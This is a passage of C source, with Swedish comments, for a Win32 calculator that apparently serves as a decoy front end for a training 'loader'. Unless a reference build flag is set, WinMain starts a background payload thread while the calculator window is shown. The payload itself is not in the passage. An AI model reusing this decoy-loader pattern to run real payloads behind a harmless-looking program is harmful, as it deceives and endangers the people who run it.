        wchar_t expression[ENTRY_CHARS + 4];
        _snwprintf(expression, ENTRY_CHARS + 4, L"%ls %lc", gStoredText, operation);
        expression[ENTRY_CHARS + 3] = L'\0';
        show_expression(expression);
        break;
    }
    case ID_CALC_EQUALS:
        compute();
        return;
    case ID_CALC_BACK:
        if (!gFresh) {
            size_t end = wcslen(gEntry);
            if (end > 1 && !(end == 2 && gEntry[0] == L'-')) {
                gEntry[end - 1] = L'\0';
            } else {
                wcscpy(gEntry, L"0");
            }
        }
        break;
    case ID_CALC_CLEAR_ENTRY:
        wcscpy(gEntry, L"0");
        gFresh = 1;
        break;
    case ID_CALC_CLEAR:
        reset();
        return;
    case ID_CALC_NEGATE:
        if (wcscmp(gEntry, L"0") != 0) {
            size_t end = wcslen(gEntry);
            if (gEntry[0] == L'-') {
                memmove(gEntry, gEntry + 1, end * sizeof(wchar_t));
            } else if (end < ENTRY_CHARS - 1) {
                memmove(gEntry + 1, gEntry, (end + 1) * sizeof(wchar_t));
                gEntry[0] = L'-';
            }
        }
        break;
    default:
        return;
    }
    show_number();
}

static void show_initial_status(void)
{
    set_status_text(1, L"Standard");
    show_expression(L"");
}

static void new_document(void)
{
    reset();
}

static void on_notify(LPARAM parameter)
{
    (void)parameter; /* knapparna meddelar sig genom WM_COMMAND */
}

static void append_edit_menu(HMENU edit)
{
    AppendMenuW(edit, MF_STRING, ID_EDIT_COPY, L"Kopiera resultat\tCtrl+C");
}

static void append_format_menu(HMENU bar)
{
    (void)bar;
}

static HACCEL create_accelerators(void)
{
    /* Samma tangenter som på ett tangentbord: siffrorna, komma eller punkt,
     * räknesättens tecken, Retur, Backsteg, Esc och Delete. */
    ACCEL table[] = {
        {0, L'0', ID_CALC_0}, {0, L'1', ID_CALC_1}, {0, L'2', ID_CALC_2}, {0, L'3', ID_CALC_3},
        {0, L'4', ID_CALC_4}, {0, L'5', ID_CALC_5}, {0, L'6', ID_CALC_6}, {0, L'7', ID_CALC_7},
        {0, L'8', ID_CALC_8}, {0, L'9', ID_CALC_9},
        {0, L',', ID_CALC_COMMA}, {0, L'.', ID_CALC_COMMA},
        {0, L'+', ID_CALC_PLUS}, {FVIRTKEY, VK_ADD, ID_CALC_PLUS},
        {0, L'-', ID_CALC_MINUS}, {FVIRTKEY, VK_SUBTRACT, ID_CALC_MINUS},
        {0, L'*', ID_CALC_TIMES}, {FVIRTKEY, VK_MULTIPLY, ID_CALC_TIMES},
        {0, L'/', ID_CALC_DIVIDE}, {FVIRTKEY, VK_DIVIDE, ID_CALC_DIVIDE},
        {FVIRTKEY, VK_RETURN, ID_CALC_EQUALS},
        {FVIRTKEY, VK_BACK, ID_CALC_BACK},
        {FVIRTKEY, VK_ESCAPE, ID_CALC_CLEAR},
        {FVIRTKEY, VK_DELETE, ID_CALC_CLEAR_ENTRY},
        {FVIRTKEY | FCONTROL, 'C', ID_EDIT_COPY},
        {FVIRTKEY | FCONTROL, 'N', ID_FILE_NEW},
    };
    return CreateAcceleratorTableW(table, ARRAYSIZE(table));
}

static void on_skin_command(WPARAM parameter)
{
    if (LOWORD(parameter) == ID_EDIT_COPY) {
        copy_text_to_clipboard(gContent, gEntry);
    } else if (LOWORD(parameter) >= ID_CALC_0 && LOWORD(parameter) <= ID_CALC_NEGATE) {
        key_pressed((int)LOWORD(parameter));
    }
}

#endif

/* ---------- Fönstret och programstart ---------- */

static void toggle_status(HWND window)
{
    RECT rect;
    gStatusVisible = !gStatusVisible;
    CheckMenuItem(gMenu, ID_VIEW_STATUS, gStatusVisible ? MF_CHECKED : MF_UNCHECKED);
    ShowWindow(gStatus, gStatusVisible ? SW_SHOW : SW_HIDE);
    GetClientRect(window, &rect);
    SendMessageW(window, WM_SIZE, SIZE_RESTORED, MAKELPARAM(rect.right, rect.bottom));
}

static void show_about(HWND window)
{
#ifdef DECOY_NO_PAYLOAD
    MessageBoxW(window,
        PROGRAM_NAME L" " DECOY_VERSION L"\n\n"
        L"Referensversion från NorthDetect Loader, ett utbildningsverktyg.\n"
        L"Den här versionen har ingen last och kör ingen kod i bakgrunden.",
        L"Om " PROGRAM_NAME, MB_OK | MB_ICONINFORMATION);
#else
    MessageBoxW(window,
        PROGRAM_NAME L" " DECOY_VERSION L"\n\n"
        L"Utbildningsdemo från NorthDetect Loader. Programmet visar det här fönstret\n"
        L"medan en ofarlig last kör i bakgrunden. Inget sparas på disk.",
        L"Om " PROGRAM_NAME, MB_OK | MB_ICONINFORMATION);
#endif
}

static HMENU create_menu(void)
{
    HMENU bar = CreateMenu();
    HMENU file = popup(bar, L"Arkiv");
    AppendMenuW(file, MF_STRING, ID_FILE_NEW, L"Ny\tCtrl+N");
    AppendMenuW(file, MF_SEPARATOR, 0, NULL);
    AppendMenuW(file, MF_STRING, ID_FILE_EXIT, L"Avsluta");
    append_edit_menu(popup(bar, L"Redigera"));
    append_format_menu(bar);
    HMENU view = popup(bar, L"Visa");
    AppendMenuW(view, MF_STRING | MF_CHECKED, ID_VIEW_STATUS, L"Statusrad");
    HMENU help = popup(bar, L"Hjälp");
    AppendMenuW(help, MF_STRING, ID_HELP_ABOUT, L"Om " PROGRAM_NAME);
    return bar;
}

static void on_command(HWND window, WPARAM parameter)
{
    switch (LOWORD(parameter)) {
    case ID_FILE_NEW: new_document(); break;
    case ID_FILE_EXIT: PostMessageW(window, WM_CLOSE, 0, 0); break;
    case ID_VIEW_STATUS: toggle_status(window); break;
    case ID_HELP_ABOUT: show_about(window); break;
    default: on_skin_command(parameter); break;
    }
}

static LRESULT CALLBACK window_proc(HWND window, UINT message, WPARAM parameter, LPARAM info)
{
    switch (message) {
    case WM_CREATE: {
        gContent = create_content(window);
        create_toolbar(window);
        gStatus = create_status(window);
        int parts[] = { px(STATUS_PART), -1 };
        SendMessageW(gStatus, SB_SETPARTS, 2, (LPARAM)parts);
        show_initial_status();
        return 0;
    }
    case WM_SIZE:
        if (parameter != SIZE_MINIMIZED) {
            layout(LOWORD(info), place_status(LOWORD(info), HIWORD(info)));
        }
        return 0;
    case WM_GETMINMAXINFO: {
        MINMAXINFO *limits = (MINMAXINFO *)info;
        limits->ptMinTrackSize.x = px(MIN_WIDTH);
        limits->ptMinTrackSize.y = px(MIN_HEIGHT);
        return 0;
    }
    case WM_COMMAND:
#if SKIN == 1
        if (HIWORD(parameter) == EN_CHANGE && (HWND)info == gContent) {
            content_changed();
        }
#endif
        on_command(window, parameter);
        break;
    case WM_NOTIFY:
        on_notify(info);
        break;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    default:
        break;
    }
    return DefWindowProcW(window, message, parameter, info);
}

int WINAPI WinMain(HINSTANCE instance, HINSTANCE previous, LPSTR command_line, int show)
{
    (void)previous;
    (void)command_line;
    gInstance = instance;

#ifdef DECOY_NO_PAYLOAD
    HANDLE thread = NULL; /* referensbyggnaden startar ingen lasttråd */
#else
    /* Lasten startar först, i bakgrunden. Fönstret behöver inte vänta på den. */
    HANDLE thread = CreateThread(NULL, 0, payload_thread, NULL, 0, NULL);
#endif

    HDC screen = GetDC(NULL);
    if (screen) {
        gDpi = (UINT)GetDeviceCaps(screen, LOGPIXELSX);
        ReleaseDC(NULL, screen);
    }
    gFont = message_font();

    INITCOMMONCONTROLSEX controls;
    controls.dwSize = sizeof(controls);
    controls.dwICC = ICC_LISTVIEW_CLASSES | ICC_BAR_CLASSES;
    InitCommonControlsEx(&controls);

    WNDCLASSW window_class;
    memset(&window_class, 0, sizeof(window_class));
    window_class.lpfnWndProc = window_proc;
    window_class.hInstance = instance;
    window_class.hCursor = LoadCursorW(NULL, IDC_ARROW);
    window_class.hIcon = LoadIconW(instance, MAKEINTRESOURCEW(1)); /* ikonen från resursfilen */
    window_class.hbrBackground = WINDOW_BACKGROUND;
    window_class.lpszClassName = L"DecoyLoaderWindow";
    RegisterClassW(&window_class);

    gMenu = create_menu();
    HACCEL accelerators = create_accelerators();

    HWND window = CreateWindowExW(0, window_class.lpszClassName, WINDOW_TITLE,
        WS_OVERLAPPEDWINDOW, CW_USEDEFAULT, CW_USEDEFAULT, px(WINDOW_WIDTH), px(WINDOW_HEIGHT),
        NULL, gMenu, instance, NULL);
    if (!window) {
        return 1;
    }
    ShowWindow(window, show);

    MSG message;
    while (GetMessageW(&message, NULL, 0, 0) > 0) {
        if (!TranslateAcceleratorW(window, accelerators, &message)) {
            TranslateMessage(&message);
            DispatchMessageW(&message);
        }
    }

    if (thread) {
        CloseHandle(thread);
    }
    DestroyAcceleratorTable(accelerators);
    return 0;
}
